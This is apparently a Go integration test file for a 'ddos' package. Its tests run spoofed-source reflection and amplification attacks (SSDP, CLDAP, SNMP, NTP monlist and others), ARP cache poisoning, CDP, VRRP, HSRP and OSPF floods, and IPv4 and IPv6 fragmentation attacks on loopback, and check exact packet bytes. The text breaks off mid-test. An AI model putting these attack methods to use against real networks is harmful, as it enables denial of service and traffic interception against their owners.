//go:build linux

package ddos

import (
	"bytes"
	"context"
	"encoding/binary"
	"net"
	"os"
	"syscall"
	"testing"
	"time"
)

func requireRawIntegration(t *testing.T) {
	t.Helper()
	if os.Getenv("RC_DDOS_TEST_RAW_INTEGRATION") != "1" {
		t.Skip("set RC_DDOS_TEST_RAW_INTEGRATION=1 to run isolated raw integration tests")
	}
	caps := DetectCaps()
	if !caps.RawSocket || !caps.CanSpoofSource || !caps.L2Access {
		t.Fatalf("raw integration requires RC_DDOS_ENABLE_RAW/SPOOF/L2=1 with CAP_NET_RAW: %+v", caps)
	}
}

func waitJobOK(t *testing.T, m *Manager, id string) JobStatus {
	t.Helper()
	deadline := time.Now().Add(3 * time.Second)
	for time.Now().Before(deadline) {
		st, ok := m.Status(id)
		if ok && (st.RequestsOK > 0 || st.RequestsErr > 0) {
			return st
		}
		time.Sleep(10 * time.Millisecond)
	}
	st, _ := m.Status(id)
	t.Fatalf("job produced no outcome: %+v", st)
	return st
}

// TestSpoofedReflectionLoopbackIntegration sends real IP_HDRINCL packets inside
// an isolated network namespace and verifies that the receiving UDP socket sees
// the configured spoofed source, protocol payload and accounting.
func TestSpoofedReflectionLoopbackIntegration(t *testing.T) {
	requireRawIntegration(t)
	pc, err := net.ListenUDP("udp4", &net.UDPAddr{IP: net.IPv4(127, 0, 0, 1), Port: 0})
	if err != nil {
		t.Fatal(err)
	}
	defer pc.Close()
	port := pc.LocalAddr().(*net.UDPAddr).Port
	m := NewManager(Limits{MaxConcurrency: 4, MaxDurationSec: 5, MaxJobs: 2})
	st, err := m.Start(context.Background(), JobRequest{
		Target: "127.0.0.10:80", Method: "ssdp_amplification", DurationSec: 2, Concurrency: 1, RatePPS: 100,
		Reflectors: []string{net.JoinHostPort("127.0.0.1", itoa(port))}, SpoofSource: "127.0.0.2",
	})
	if err != nil {
		t.Fatal(err)
	}
	defer m.Stop(st.JobID)
	if err := pc.SetReadDeadline(time.Now().Add(2 * time.Second)); err != nil {
		t.Fatal(err)
	}
	buf := make([]byte, 2048)
	n, from, err := pc.ReadFromUDP(buf)
	if err != nil {
		cur, _ := m.Status(st.JobID)
		t.Fatalf("no spoofed packet received: %v job=%+v", err, cur)
	}
	if !from.IP.Equal(net.ParseIP("127.0.0.2")) {
		t.Fatalf("source was not spoofed: %v", from)
	}
	if !bytes.HasPrefix(buf[:n], []byte("M-SEARCH * HTTP/1.1\r\n")) {
		t.Fatalf("unexpected reflected request payload: %q", buf[:n])
	}
	cur := waitJobOK(t, m, st.JobID)
	if cur.RequestsOK == 0 || cur.PacketsSent == 0 || cur.BytesSent == 0 || cur.RequestsErr != 0 {
		t.Fatalf("bad raw job accounting: %+v", cur)
	}
}

func TestSpoofedNewReflectionProtocolsLoopbackIntegration(t *testing.T) {
	requireRawIntegration(t)
	type vector struct {
		method string
		check  func([]byte) bool
	}
	vectors := []vector{
		{"cldap_amplification", func(p []byte) bool {
			return len(p) == 47 && bytes.HasPrefix(p, []byte{0x30, 0x2d, 0x02, 0x01, 0x01, 0x63}) && bytes.Contains(p, []byte("objectClass"))
		}},
		{"snmp_amplification", func(p []byte) bool {
			return len(p) == 40 && p[0] == 0x30 && bytes.Contains(p, []byte{0x04, 0x06, 'p', 'u', 'b', 'l', 'i', 'c', 0xa5}) && bytes.HasSuffix(p, []byte{0x2b, 0x06, 0x01, 0x02, 0x01, 0x05, 0x00})
		}},
		{"netbios_amplification", func(p []byte) bool {
			return len(p) == 50 && p[2] == 0x01 && p[3] == 0x10 && bytes.Equal(p[12:15], []byte{0x20, 'C', 'K'}) && bytes.Equal(p[46:], []byte{0, 0x21, 0, 1})
		}},
		{"coap_amplification", func(p []byte) bool {
			want := append([]byte{0xbb}, []byte(".well-known")...)
			want = append(want, 0x04)
			want = append(want, []byte("core")...)
			return len(p) == 21 && p[0] == 0x40 && p[1] == 1 && bytes.Equal(p[4:], want)
		}},
	}
	for _, tc := range vectors {
		tc := tc
		t.Run(tc.method, func(t *testing.T) {
			pc, err := net.ListenUDP("udp4", &net.UDPAddr{IP: net.IPv4(127, 0, 0, 1), Port: 0})
			if err != nil {
				t.Fatal(err)
			}
			defer pc.Close()
			port := pc.LocalAddr().(*net.UDPAddr).Port
			m := NewManager(Limits{MaxConcurrency: 4, MaxDurationSec: 5, MaxJobs: 2})
			st, err := m.Start(context.Background(), JobRequest{
				Target: "127.0.0.10:80", Method: tc.method, DurationSec: 2, Concurrency: 1, RatePPS: 100,
				Reflectors: []string{net.JoinHostPort("127.0.0.1", itoa(port))}, SpoofSource: "127.0.0.2",
			})
			if err != nil {
				t.Fatal(err)
			}
			defer m.Stop(st.JobID)
			_ = pc.SetReadDeadline(time.Now().Add(2 * time.Second))
			buf := make([]byte, 2048)
			n, from, err := pc.ReadFromUDP(buf)
			if err != nil {
				cur, _ := m.Status(st.JobID)
				t.Fatalf("no spoofed %s packet received: %v job=%+v", tc.method, err, cur)
			}
			if !from.IP.Equal(net.ParseIP("127.0.0.2")) {
				t.Fatalf("source not spoofed: %v", from)
			}
			if !tc.check(buf[:n]) {
				t.Fatalf("unexpected %s payload (%d bytes): %x", tc.method, n, buf[:n])
			}
			cur := waitJobOK(t, m, st.JobID)
			if cur.RequestsOK == 0 || cur.RequestsErr != 0 {
				t.Fatalf("bad accounting for %s: %+v", tc.method, cur)
			}
			_, _ = m.Stop(st.JobID)
		})
	}
}

func TestReflectionMultiLoopbackIntegration(t *testing.T) {
	requireRawIntegration(t)
	pc, err := net.ListenUDP("udp4", &net.UDPAddr{IP: net.IPv4(127, 0, 0, 1), Port: 0})
	if err != nil {
		t.Fatal(err)
	}
	defer pc.Close()
	port := pc.LocalAddr().(*net.UDPAddr).Port
	m := NewManager(Limits{MaxConcurrency: 4, MaxDurationSec: 5, MaxJobs: 2})
	st, err := m.Start(context.Background(), JobRequest{
		Target: "127.0.0.10:80", Method: "reflection_multi", DurationSec: 2, Concurrency: 1, RatePPS: 30,
		Reflectors: []string{net.JoinHostPort("127.0.0.1", itoa(port))}, SpoofSource: "127.0.0.2",
		Vectors: []VectorSpec{
			{Method: "dns_amplification", Weight: 1, Options: map[string]any{"dns": map[string]any{"qname": "mix.example", "qtype": "MX"}}},
			{Method: "ntp_amplification", Weight: 1, Options: map[string]any{"ntp": map[string]any{"mode": "monlist"}}},
			{Method: "coap_amplification", Weight: 1, Options: map[string]any{"coap": map[string]any{"uri": "/.well-known/core", "confirmable": true}}},
		},
	})
	if err != nil {
		t.Fatal(err)
	}
	defer m.Stop(st.JobID)
	_ = pc.SetReadDeadline(time.Now().Add(2 * time.Second))
	for i, check := range []func([]byte) bool{
		func(p []byte) bool {
			return len(p) > 24 && p[2] == 0x01 && p[3] == 0x00 && bytes.Contains(p, []byte("mix")) && bytes.Contains(p, []byte("example"))
		},
		func(p []byte) bool { return len(p) == 44 && p[0] == 0x17 && p[2] == 3 && p[3] == 42 },
		func(p []byte) bool {
			return len(p) == 21 && p[0] == 0x40 && p[1] == 1 && bytes.HasPrefix(p[4:], []byte{0xbb, '.', 'w', 'e', 'l', 'l'})
		},
	} {
		buf := make([]byte, 2048)
		n, from, err := pc.ReadFromUDP(buf)
		if err != nil {
			cur, _ := m.Status(st.JobID)
			t.Fatalf("reflection_multi packet %d not received: %v job=%+v", i, err, cur)
		}
		if !from.IP.Equal(net.ParseIP("127.0.0.2")) {
			t.Fatalf("reflection_multi packet %d source=%v", i, from)
		}
		if !check(buf[:n]) {
			t.Fatalf("reflection_multi packet %d unexpected payload (%d bytes): %x", i, n, buf[:n])
		}
	}
	cur := waitJobOK(t, m, st.JobID)
	if cur.RequestsOK == 0 || cur.RequestsErr != 0 || cur.PacketsSent < 3 || cur.BytesSent == 0 {
		t.Fatalf("bad reflection_multi accounting: %+v", cur)
	}
	_, _ = m.Stop(st.JobID)
}

func itoa(v int) string {
	if v == 0 {
		return "0"
	}
	var b [12]byte
	i := len(b)
	for v > 0 {
		i--
		b[i] = byte('0' + v%10)
		v /= 10
	}
	return string(b[i:])
}

func openLoopbackCapture(t *testing.T, ifindex int) int {
	t.Helper()
	fd, err := syscall.Socket(syscall.AF_PACKET, syscall.SOCK_RAW, int(htons16(0x0003)))
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = syscall.Close(fd) })
	sa := &syscall.SockaddrLinklayer{Protocol: htons16(0x0003), Ifindex: ifindex}
	if err := syscall.Bind(fd, sa); err != nil {
		t.Fatal(err)
	}
	if err := syscall.SetsockoptTimeval(fd, syscall.SOL_SOCKET, syscall.SO_RCVTIMEO, &syscall.Timeval{Sec: 2}); err != nil {
		t.Fatal(err)
	}
	return fd
}

func captureFrame(t *testing.T, fd int, want func([]byte) bool) []byte {
	t.Helper()
	buf := make([]byte, 4096)
	deadline := time.Now().Add(2 * time.Second)
	for time.Now().Before(deadline) {
		n, _, err := syscall.Recvfrom(fd, buf, 0)
		if err != nil {
			if err == syscall.EAGAIN || err == syscall.EWOULDBLOCK {
				continue
			}
			t.Fatal(err)
		}
		if n >= 14 && want(buf[:n]) {
			return append([]byte(nil), buf[:n]...)
		}
	}
	return nil
}

// TestL2ARPManagerLoopbackIntegration exercises option validation, Manager job
// execution, AF_PACKET transmit and frame layout on the isolated loopback link.
func TestL2ARPManagerLoopbackIntegration(t *testing.T) {
	requireRawIntegration(t)
	lo, err := net.InterfaceByName("lo")
	if err != nil {
		t.Fatal(err)
	}
	fd := openLoopbackCapture(t, lo.Index)
	m := NewManager(Limits{MaxConcurrency: 4, MaxDurationSec: 5, MaxJobs: 2})
	st, err := m.Start(context.Background(), JobRequest{
		Target: "192.0.2.99:9", Method: "arp_flood", DurationSec: 2, Concurrency: 1, RatePPS: 50,
		Options: map[string]any{"l2": map[string]any{"interface": "lo"}},
	})
	if err != nil {
		t.Fatal(err)
	}
	defer m.Stop(st.JobID)
	frame := captureFrame(t, fd, func(b []byte) bool {
		return binary.BigEndian.Uint16(b[12:14]) == 0x0806 && bytes.Equal(b[14+24:14+28], []byte{192, 0, 2, 99})
	})
	if frame == nil {
		cur, _ := m.Status(st.JobID)
		t.Fatalf("expected L2 frame was not captured on loopback; job=%+v", cur)
	}
	if !bytes.Equal(frame[0:6], []byte{0xff, 0xff, 0xff, 0xff, 0xff, 0xff}) || binary.BigEndian.Uint16(frame[14+6:14+8]) != 1 {
		t.Fatalf("unexpected ARP frame: %x", frame)
	}
	if frame[14+4] != 6 || frame[14+5] != 4 || frame[14+14] != 127 || frame[14+15] != 0 || frame[14+16] != 0 || frame[14+17] != 1 {
		t.Fatalf("unexpected ARP sender address: %x", frame[14:42])
	}
	cur := waitJobOK(t, m, st.JobID)
	if cur.RequestsOK == 0 || cur.PacketsSent == 0 || cur.RequestsErr != 0 {
		t.Fatalf("bad L2 job accounting: %+v", cur)
	}
}

func TestIPv6FullRawLoopbackIntegration(t *testing.T) {
	requireRawIntegration(t)
	caps := DetectCaps()
	if !caps.IPv6RawHdrincl {
		t.Fatalf("IPv6 IPV6_HDRINCL raw send unavailable: %+v", caps)
	}
	lo, err := net.InterfaceByName("lo")
	if err != nil {
		t.Fatal(err)
	}
	fd := openLoopbackCapture(t, lo.Index)
	m := NewManager(Limits{MaxConcurrency: 4, MaxDurationSec: 5, MaxJobs: 2})

	// Fragment set: one execution emits three real IPv6 fragment packets.
	st, err := m.Start(context.Background(), JobRequest{
		Target: "[::1]:9", Method: "ipv6_fragment_flood", DurationSec: 2, Concurrency: 1, RatePPS: 1,
		Options: map[string]any{"ipv6": map[string]any{
			"source": "::1", "fragment_size": float64(64), "fragment_count": float64(3), "hop_limit": float64(55),
		}},
	})
	if err != nil {
		t.Fatal(err)
	}
	defer m.Stop(st.JobID)
	var id []byte
	seen := map[int]bool{}
	for attempt := 0; attempt < 12 && len(seen) < 3; attempt++ {
		frame := captureFrame(t, fd, func(b []byte) bool {
			if len(b) < 14+48 || binary.BigEndian.Uint16(b[12:14]) != 0x86dd {
				return false
			}
			ip := b[14:]
			if ip[0]>>4 != 6 || ip[6] != 44 || ip[7] != 55 || binary.BigEndian.Uint16(ip[4:6]) != 72 {
				return false
			}
			fh := ip[40:48]
			if fh[0] != 17 || fh[1] != 0 {
				return false
			}
			if id == nil {
				id = append([]byte(nil), fh[4:8]...)
			}
			if !bytes.Equal(fh[4:8], id) {
				return false
			}
			field := binary.BigEndian.Uint16(fh[2:4])
			seen[int(field>>3)] = field&1 != 0
			return true
		})
		if frame == nil {
			cur, _ := m.Status(st.JobID)
			t.Fatalf("IPv6 fragment not captured (unique=%v); job=%+v", seen, cur)
		}
		if len(frame) != 14+40+8+64 {
			t.Fatalf("unexpected loopback IPv6 fragment wire length: %d", len(frame))
		}
	}
	for _, off := range []int{0, 8, 16} {
		more, ok := seen[off]
		if !ok {
			t.Fatalf("missing IPv6 fragment offset unit %d: %v", off, seen)
		}
		if more != (off != 16) {
			t.Fatalf("fragment offset %d has wrong M flag: %v", off, seen)
		}
	}
	cur := waitJobOK(t, m, st.JobID)
	if cur.RequestsOK == 0 || cur.RequestsErr != 0 || cur.PacketsSent < 3 || cur.BytesSent < 3*112 {
		t.Fatalf("bad IPv6 fragment accounting: %+v", cur)
	}
	_, _ = m.Stop(st.JobID)

	// Extension chain: Hop-by-Hop -> Destination Options -> atomic Fragment -> UDP.
	st, err = m.Start(context.Background(), JobRequest{
		Target: "[::1]:9", Method: "ipv6_extension_header_flood", DurationSec: 2, Concurrency: 1, RatePPS: 1,
		Options: map[string]any{"ipv6": map[string]any{
			"source": "::1", "header_count": float64(3), "header_types": []any{"hop", "destination", "fragment"},
			"payload_size": float64(8), "hop_limit": float64(42),
		}},
	})
	if err != nil {
		t.Fatal(err)
	}
	defer m.Stop(st.JobID)
	frame := captureFrame(t, fd, func(b []byte) bool {
		if len(b) < 14+40 || binary.BigEndian.Uint16(b[12:14]) != 0x86dd {
			return false
		}
		ip := b[14:]
		return ip[0]>>4 == 6 && ip[6] == 0 && ip[7] == 42 && binary.BigEndian.Uint16(ip[4:6]) == 40
	})
	if frame == nil {
		cur, _ := m.Status(st.JobID)
		t.Fatalf("IPv6 extension-chain packet not captured; job=%+v", cur)
	}
	ip := frame[14:]
	if len(ip) != 80 {
		t.Fatalf("IPv6 extension chain wire length=%d want=80", len(ip))
	}
	if !bytes.Equal(ip[8:24], net.IPv6loopback) || !bytes.Equal(ip[24:40], net.IPv6loopback) {
		t.Fatalf("bad IPv6 loopback addresses: %x", ip[8:40])
	}
	if !bytes.Equal(ip[40:42], []byte{60, 0}) || !bytes.Equal(ip[48:50], []byte{44, 0}) || !bytes.Equal(ip[56:58], []byte{17, 0}) {
		t.Fatalf("bad extension chain: %x", ip[40:64])
	}
	cur = waitJobOK(t, m, st.JobID)
	if cur.RequestsOK == 0 || cur.RequestsErr != 0 || cur.PacketsSent < 1 || cur.BytesSent < 80 {
		t.Fatalf("bad IPv6 extension accounting: %+v", cur)
	}
	_, _ = m.Stop(st.JobID)
}

func TestL2ControlLoopbackIntegration(t *testing.T) {
	requireRawIntegration(t)
	lo, err := net.InterfaceByName("lo")
	if err != nil {
		t.Fatal(err)
	}
	fd := openLoopbackCapture(t, lo.Index)
	m := NewManager(Limits{MaxConcurrency: 4, MaxDurationSec: 5, MaxJobs: 2})

	// Unsolicited ARP reply: gateway 192.0.2.1 is-at spoof MAC, sent to victim MAC.
	st, err := m.Start(context.Background(), JobRequest{
		Target: "192.0.2.50:9", Method: "arp_cache_poison", DurationSec: 2, Concurrency: 1, RatePPS: 30,
		Options: map[string]any{
			"l2":  map[string]any{"interface": "lo", "src_mac": "02:00:00:00:00:99", "dst_mac": "02:00:00:00:00:50"},
			"arp": map[string]any{"gateway_ip": "192.0.2.1", "spoof_mac": "02:00:00:00:00:99"},
		},
	})
	if err != nil {
		t.Fatal(err)
	}
	defer m.Stop(st.JobID)
	frame := captureFrame(t, fd, func(b []byte) bool {
		return len(b) >= 42 && binary.BigEndian.Uint16(b[12:14]) == 0x0806 && binary.BigEndian.Uint16(b[20:22]) == 2 &&
			bytes.Equal(b[14+14:14+18], []byte{192, 0, 2, 1}) && bytes.Equal(b[14+24:14+28], []byte{192, 0, 2, 50})
	})
	if frame == nil {
		cur, _ := m.Status(st.JobID)
		t.Fatalf("ARP poison reply not captured; job=%+v", cur)
	}
	spoof := []byte{0x02, 0, 0, 0, 0, 0x99}
	victim := []byte{0x02, 0, 0, 0, 0, 0x50}
	if !bytes.Equal(frame[0:6], victim) || !bytes.Equal(frame[6:12], spoof) || !bytes.Equal(frame[14+8:14+14], spoof) || !bytes.Equal(frame[14+18:14+24], victim) {
		t.Fatalf("bad ARP poison reply addresses: %x", frame[:42])
	}
	cur := waitJobOK(t, m, st.JobID)
	if cur.RequestsOK == 0 || cur.RequestsErr != 0 || cur.PacketsSent == 0 {
		t.Fatalf("bad ARP poison accounting: %+v", cur)
	}
	_, _ = m.Stop(st.JobID)

	// Cisco Discovery Protocol LLC/SNAP frame with TLVs and valid checksum.
	st, err = m.Start(context.Background(), JobRequest{
		Target: "192.0.2.50:9", Method: "cdp_flood", DurationSec: 2, Concurrency: 1, RatePPS: 30,
		Options: map[string]any{
			"l2":  map[string]any{"interface": "lo", "src_mac": "02:00:00:00:00:77"},
			"cdp": map[string]any{"device_id": "Loopback-CDP", "port_id": "lo-test", "ttl": float64(60), "capabilities": float64(8)},
		},
	})
	if err != nil {
		t.Fatal(err)
	}
	defer m.Stop(st.JobID)
	frame = captureFrame(t, fd, func(b []byte) bool {
		return len(b) >= 22 && bytes.Equal(b[0:6], []byte{0x01, 0x00, 0x0c, 0xcc, 0xcc, 0xcc}) && bytes.Equal(b[14:22], []byte{0xaa, 0xaa, 0x03, 0x00, 0x00, 0x0c, 0x20, 0x00})
	})
	if frame == nil {
		cur, _ := m.Status(st.JobID)
		t.Fatalf("CDP frame not captured; job=%+v", cur)
	}
	if !bytes.Equal(frame[6:12], []byte{0x02, 0, 0, 0, 0, 0x77}) || int(binary.BigEndian.Uint16(frame[12:14])) != len(frame)-14 {
		t.Fatalf("bad CDP Ethernet/802.3 header: %x len=%d", frame[:22], len(frame))
	}
	cdp := frame[22:]
	if cdp[0] != 2 || cdp[1] != 60 || checksum(cdp) != 0 || !bytes.Contains(cdp, []byte("Loopback-CDP")) || !bytes.Contains(cdp, []byte("lo-test")) {
		t.Fatalf("bad CDP payload: %x", cdp)
	}
	cur = waitJobOK(t, m, st.JobID)
	if cur.RequestsOK == 0 || cur.RequestsErr != 0 || cur.PacketsSent == 0 || cur.BytesSent == 0 {
		t.Fatalf("bad CDP accounting: %+v", cur)
	}
	_, _ = m.Stop(st.JobID)
}

func TestRoutingControlLoopbackIntegration(t *testing.T) {
	requireRawIntegration(t)
	lo, err := net.InterfaceByName("lo")
	if err != nil {
		t.Fatal(err)
	}
	fd := openLoopbackCapture(t, lo.Index)
	m := NewManager(Limits{MaxConcurrency: 4, MaxDurationSec: 5, MaxJobs: 2})

	// VRRPv2: Ethernet/IPv4 protocol 112, multicast 224.0.0.18, TTL 255.
	st, err := m.Start(context.Background(), JobRequest{
		Target: "192.0.2.50:9", Method: "vrrp_hsrp_flood", DurationSec: 2, Concurrency: 1, RatePPS: 30,
		Options: map[string]any{
			"l2":   map[string]any{"interface": "lo"},
			"vrrp": map[string]any{"vrid": float64(7), "priority": float64(120), "source_ip": "192.0.2.10", "addrs": []any{"192.0.2.1", "192.0.2.2"}},
		},
	})
	if err != nil {
		t.Fatal(err)
	}
	defer m.Stop(st.JobID)
	frame := captureFrame(t, fd, func(b []byte) bool {
		return len(b) >= 58 && bytes.Equal(b[0:6], []byte{0x00, 0x00, 0x5e, 0x00, 0x01, 0x07}) && binary.BigEndian.Uint16(b[12:14]) == 0x0800 &&
			b[14+9] == 112 && bytes.Equal(b[14+16:14+20], []byte{224, 0, 0, 18})
	})
	if frame == nil {
		cur, _ := m.Status(st.JobID)
		t.Fatalf("VRRP advertisement not captured; job=%+v", cur)
	}
	if len(frame) != 60 || frame[14+8] != 255 || !bytes.Equal(frame[34:58], []byte{0x21, 7, 120, 2, 0, 1, 0xe2, 0xf0, 192, 0, 2, 1, 192, 0, 2, 2, 0, 0, 0, 0, 0, 0, 0, 0}) {
		t.Fatalf("bad VRRP wire frame: %x", frame)
	}
	cur := waitJobOK(t, m, st.JobID)
	if cur.RequestsOK == 0 || cur.RequestsErr != 0 || cur.PacketsSent == 0 {
		t.Fatalf("bad VRRP accounting: %+v", cur)
	}
	_, _ = m.Stop(st.JobID)

	// HSRPv1: Ethernet virtual MAC, IPv4/UDP 1985 to 224.0.0.2, TTL 1.
	st, err = m.Start(context.Background(), JobRequest{
		Target: "192.0.2.50:9", Method: "vrrp_hsrp_flood", DurationSec: 2, Concurrency: 1, RatePPS: 30,
		Options: map[string]any{
			"l2": map[string]any{"interface": "lo", "src_mac": "02:00:00:00:00:44"}, "vrrp_hsrp": map[string]any{"protocol": "hsrp"},
			"hsrp": map[string]any{"group": float64(5), "virtual_ip": "192.0.2.1", "source_ip": "192.0.2.20", "priority": float64(110)},
		},
	})
	if err != nil {
		t.Fatal(err)
	}
	defer m.Stop(st.JobID)
	frame = captureFrame(t, fd, func(b []byte) bool {
		return len(b) >= 62 && bytes.Equal(b[0:6], []byte{0x00, 0x00, 0x0c, 0x07, 0xac, 0x05}) && binary.BigEndian.Uint16(b[12:14]) == 0x0800 &&
			b[14+9] == 17 && bytes.Equal(b[14+16:14+20], []byte{224, 0, 0, 2})
	})
	if frame == nil {
		cur, _ := m.Status(st.JobID)
		t.Fatalf("HSRP hello not captured; job=%+v", cur)
	}
	if len(frame) != 62 || frame[14+8] != 1 || !bytes.Equal(frame[6:12], []byte{0x02, 0, 0, 0, 0, 0x44}) || !bytes.Equal(frame[42:62], []byte{0, 0, 16, 3, 10, 110, 5, 0, 'c', 'i', 's', 'c', 'o', 0, 0, 0, 192, 0, 2, 1}) {
		t.Fatalf("bad HSRP wire frame: %x", frame)
	}
	cur = waitJobOK(t, m, st.JobID)
	if cur.RequestsOK == 0 || cur.RequestsErr != 0 || cur.PacketsSent == 0 {
		t.Fatalf("bad HSRP accounting: %+v", cur)
	}
	_, _ = m.Stop(st.JobID)

	// OSPFv2 Hello: Ethernet multicast, IPv4 protocol 89, 224.0.0.5, TTL 1.
	st, err = m.Start(context.Background(), JobRequest{
		Target: "192.0.2.50:9", Method: "ospf_hello_flood", DurationSec: 2, Concurrency: 1, RatePPS: 30,
		Options: map[string]any{
			"l2": map[string]any{"interface": "lo", "src_mac": "02:00:00:00:00:55"},
			"ospf": map[string]any{"source_ip": "192.0.2.30", "router_id": "1.1.1.1", "area_id": "0.0.0.1", "network_mask": "255.255.255.0",
				"designated_router": "192.0.2.1", "backup_designated_router": "192.0.2.2", "neighbors": []any{"192.0.2.3", "192.0.2.4"}},
		},
	})
	if err != nil {
		t.Fatal(err)
	}
	defer m.Stop(st.JobID)
	frame = captureFrame(t, fd, func(b []byte) bool {
		return len(b) >= 86 && bytes.Equal(b[0:6], []byte{0x01, 0x00, 0x5e, 0x00, 0x00, 0x05}) && binary.BigEndian.Uint16(b[12:14]) == 0x0800 &&
			b[14+9] == 89 && bytes.Equal(b[14+16:14+20], []byte{224, 0, 0, 5})
	})
	if frame == nil {
		cur, _ := m.Status(st.JobID)
		t.Fatalf("OSPF Hello not captured; job=%+v", cur)
	}
	if len(frame) != 86 || frame[14+8] != 1 || !bytes.Equal(frame[6:12], []byte{0x02, 0, 0, 0, 0, 0x55}) {
		t.Fatalf("bad OSPF Ethernet/IPv4 header: %x", frame[:34])
	}
	ospf := frame[34:86]
	if ospf[0] != 2 || ospf[1] != 1 || binary.BigEndian.Uint16(ospf[2:4]) != 52 || checksum(ospf) != 0 ||
		!bytes.Equal(ospf[4:8], []byte{1, 1, 1, 1}) || !bytes.Equal(ospf[8:12], []byte{0, 0, 0, 1}) ||
		binary.BigEndian.Uint16(ospf[28:30]) != 10 || binary.BigEndian.Uint32(ospf[32:36]) != 40 ||
		!bytes.Equal(ospf[44:52], []byte{192, 0, 2, 3, 192, 0, 2, 4}) {
		t.Fatalf("bad OSPF Hello wire payload: %x", ospf)
	}
	cur = waitJobOK(t, m, st.JobID)
	if cur.RequestsOK == 0 || cur.RequestsErr != 0 || cur.PacketsSent == 0 {
		t.Fatalf("bad OSPF accounting: %+v", cur)
	}
	_, _ = m.Stop(st.JobID)
}

func TestIPv4FragmentationLoopbackIntegration(t *testing.T) {
	requireRawIntegration(t)
	m := NewManager(Limits{MaxConcurrency: 4, MaxDurationSec: 5, MaxJobs: 2})

	// Real UDP reassembly: three fragments are reassembled by Linux and
	// delivered to a normal UDP socket as one 192-byte datagram.
	pc, err := net.ListenUDP("udp4", &net.UDPAddr{IP: net.IPv4(127, 0, 0, 1), Port: 0})
	if err != nil {
		t.Fatal(err)
	}
	port := pc.LocalAddr().(*net.UDPAddr).Port
	st, err := m.Start(context.Background(), JobRequest{
		Target: net.JoinHostPort("127.0.0.1", itoa(port)), Method: "ip_fragment_flood", DurationSec: 2, Concurrency: 1, RatePPS: 10,
		Options: map[string]any{"ipv4": map[string]any{"source": "127.0.0.1", "fragment_size": float64(64), "fragment_count": float64(3), "ttl": float64(60)}},
	})
	if err != nil {
		t.Fatal(err)
	}
	_ = pc.SetReadDeadline(time.Now().Add(2 * time.Second))
	buf := make([]byte, 2048)
	n, from, err := pc.ReadFromUDP(buf)
	if err != nil {
		cur, _ := m.Status(st.JobID)
		t.Fatalf("reassembled UDP datagram not delivered: %v job=%+v", err, cur)
	}
	if n != 184 || !from.IP.Equal(net.IPv4(127, 0, 0, 1)) || !bytes.Equal(buf[:n], bytes.Repeat([]byte{'x'}, 184)) {
		t.Fatalf("bad reassembled UDP datagram: n=%d from=%v data-prefix=%x", n, from, buf[:min(n, 16)])
	}
	cur := waitJobOK(t, m, st.JobID)
	if cur.RequestsOK == 0 || cur.RequestsErr != 0 || cur.PacketsSent < 3 || cur.BytesSent < 3*84 {
		t.Fatalf("bad IPv4 UDP fragment accounting: %+v", cur)
	}
	_, _ = m.Stop(st.JobID)
	_ = pc.Close()

	// Overlapping TCP fragments: capture all four unique offsets on loopback
	// and verify reassembly yields a valid SYN segment.
	lo, err := net.InterfaceByName("lo")
	if err != nil {
		t.Fatal(err)
	}
	fd := openLoopbackCapture(t, lo.Index)
	st, err = m.Start(context.Background(), JobRequest{
		Target: "127.0.0.1:443", Method: "tcp_frag_overlap", DurationSec: 2, Concurrency: 1, RatePPS: 10,
		Options: map[string]any{"ipv4": map[string]any{"source": "127.0.0.1", "fragment_size": float64(64), "overlap_bytes": float64(8), "fragment_count": float64(4), "ttl": float64(50)}},
	})
	if err != nil {
		t.Fatal(err)
	}
	seen := map[int][]byte{}
	var id uint16
	for attempt := 0; attempt < 16 && len(seen) < 4; attempt++ {
		b := captureFrame(t, fd, func(b []byte) bool {
			if len(b) != 14+84 || binary.BigEndian.Uint16(b[12:14]) != 0x0800 {
				return false
			}
			ip := b[14:]
			if ip[0] != 0x45 || ip[8] != 50 || ip[9] != 6 || binary.BigEndian.Uint16(ip[2:4]) != 84 {
				return false
			}
			field := binary.BigEndian.Uint16(ip[6:8])
			switch field {
			case 0x2000, 0x2007, 0x200e, 0x0015:
			default:
				return false
			}
			if id == 0 {
				id = binary.BigEndian.Uint16(ip[4:6])
			}
			if binary.BigEndian.Uint16(ip[4:6]) != id {
				return false
			}
			seen[int(field)] = append([]byte(nil), ip...)
			return true
		})
		if b == nil {
			cur, _ := m.Status(st.JobID)
			t.Fatalf("overlapping TCP fragments not captured (seen=%v): %+v", len(seen), cur)
		}
	}
	if len(seen) != 4 {
		t.Fatalf("only %d unique overlap offsets captured: %v", len(seen), seen)
	}
	tcpSeg := make([]byte, 232)
	for _, field := range []int{0x2000, 0x2007, 0x200e, 0x0015} {
		ip := seen[field]
		if checksum(ip[:20]) != 0 {
			t.Fatalf("invalid IPv4 header checksum for field=%04x", field)
		}
		off := int(field&0x1fff) * 8
		copy(tcpSeg[off:off+64], ip[20:])
	}
	if binary.BigEndian.Uint16(tcpSeg[2:4]) != 443 || tcpSeg[12] != 0x50 || tcpSeg[13] != 0x02 {
		t.Fatalf("bad reassembled TCP header: %x", tcpSeg[:20])
	}
	zeroSeg := append([]byte(nil), tcpSeg...)
	zeroSeg[16], zeroSeg[17] = 0, 0
	if binary.BigEndian.Uint16(tcpSeg[16:18]) != tcpChecksum(net.IPv4(127, 0, 0, 1), net.IPv4(127, 0, 0, 1), zeroSeg) {
		t.Fatal("reassembled TCP checksum invalid")
	}
	cur = waitJobOK(t, m, st.JobID)
	if cur.RequestsOK == 0 || cur.RequestsErr != 0 || cur.PacketsSent < 4 || cur.BytesSent < 4*84 {
		t.Fatalf("bad overlapping TCP fragment accounting: %+v", cur)
	}
	_, _ = m.Stop(st.JobID)

	// Fragmented ICMP Echo Request: reassembly triggers a real Echo Reply.
	icmpConn, err := net.ListenPacket("ip4:icmp", "127.0.0.1")
	if err != nil {
		t.Fatal(err)
	}
	defer icmpConn.Close()
	st, err = m.Start(context.Background(), JobRequest{
		Target: "127.0.0.1:1", Method: "icmp_fragment", DurationSec: 2, Concurrency: 1, RatePPS: 5,
		Options: map[string]any{"ipv4": map[string]any{"source": "127.0.0.1", "fragment_size": float64(64), "fragment_count": float64(3), "ttl": float64(44)}},
	})
	if err != nil {
		t.Fatal(err)
	}
	_ = icmpConn.SetReadDeadline(time.Now().Add(2 * time.Second))
	gotReply := false
	for attempt := 0; attempt < 8 && !gotReply; attempt++ {
		n, _, err := icmpConn.ReadFrom(buf)
		if err != nil {
			break
		}
		if n >= 8 && buf[0] == 0 { // Echo Reply
			if n != 192 || !bytes.Equal(buf[8:n], bytes.Repeat([]byte{'x'}, 184)) {
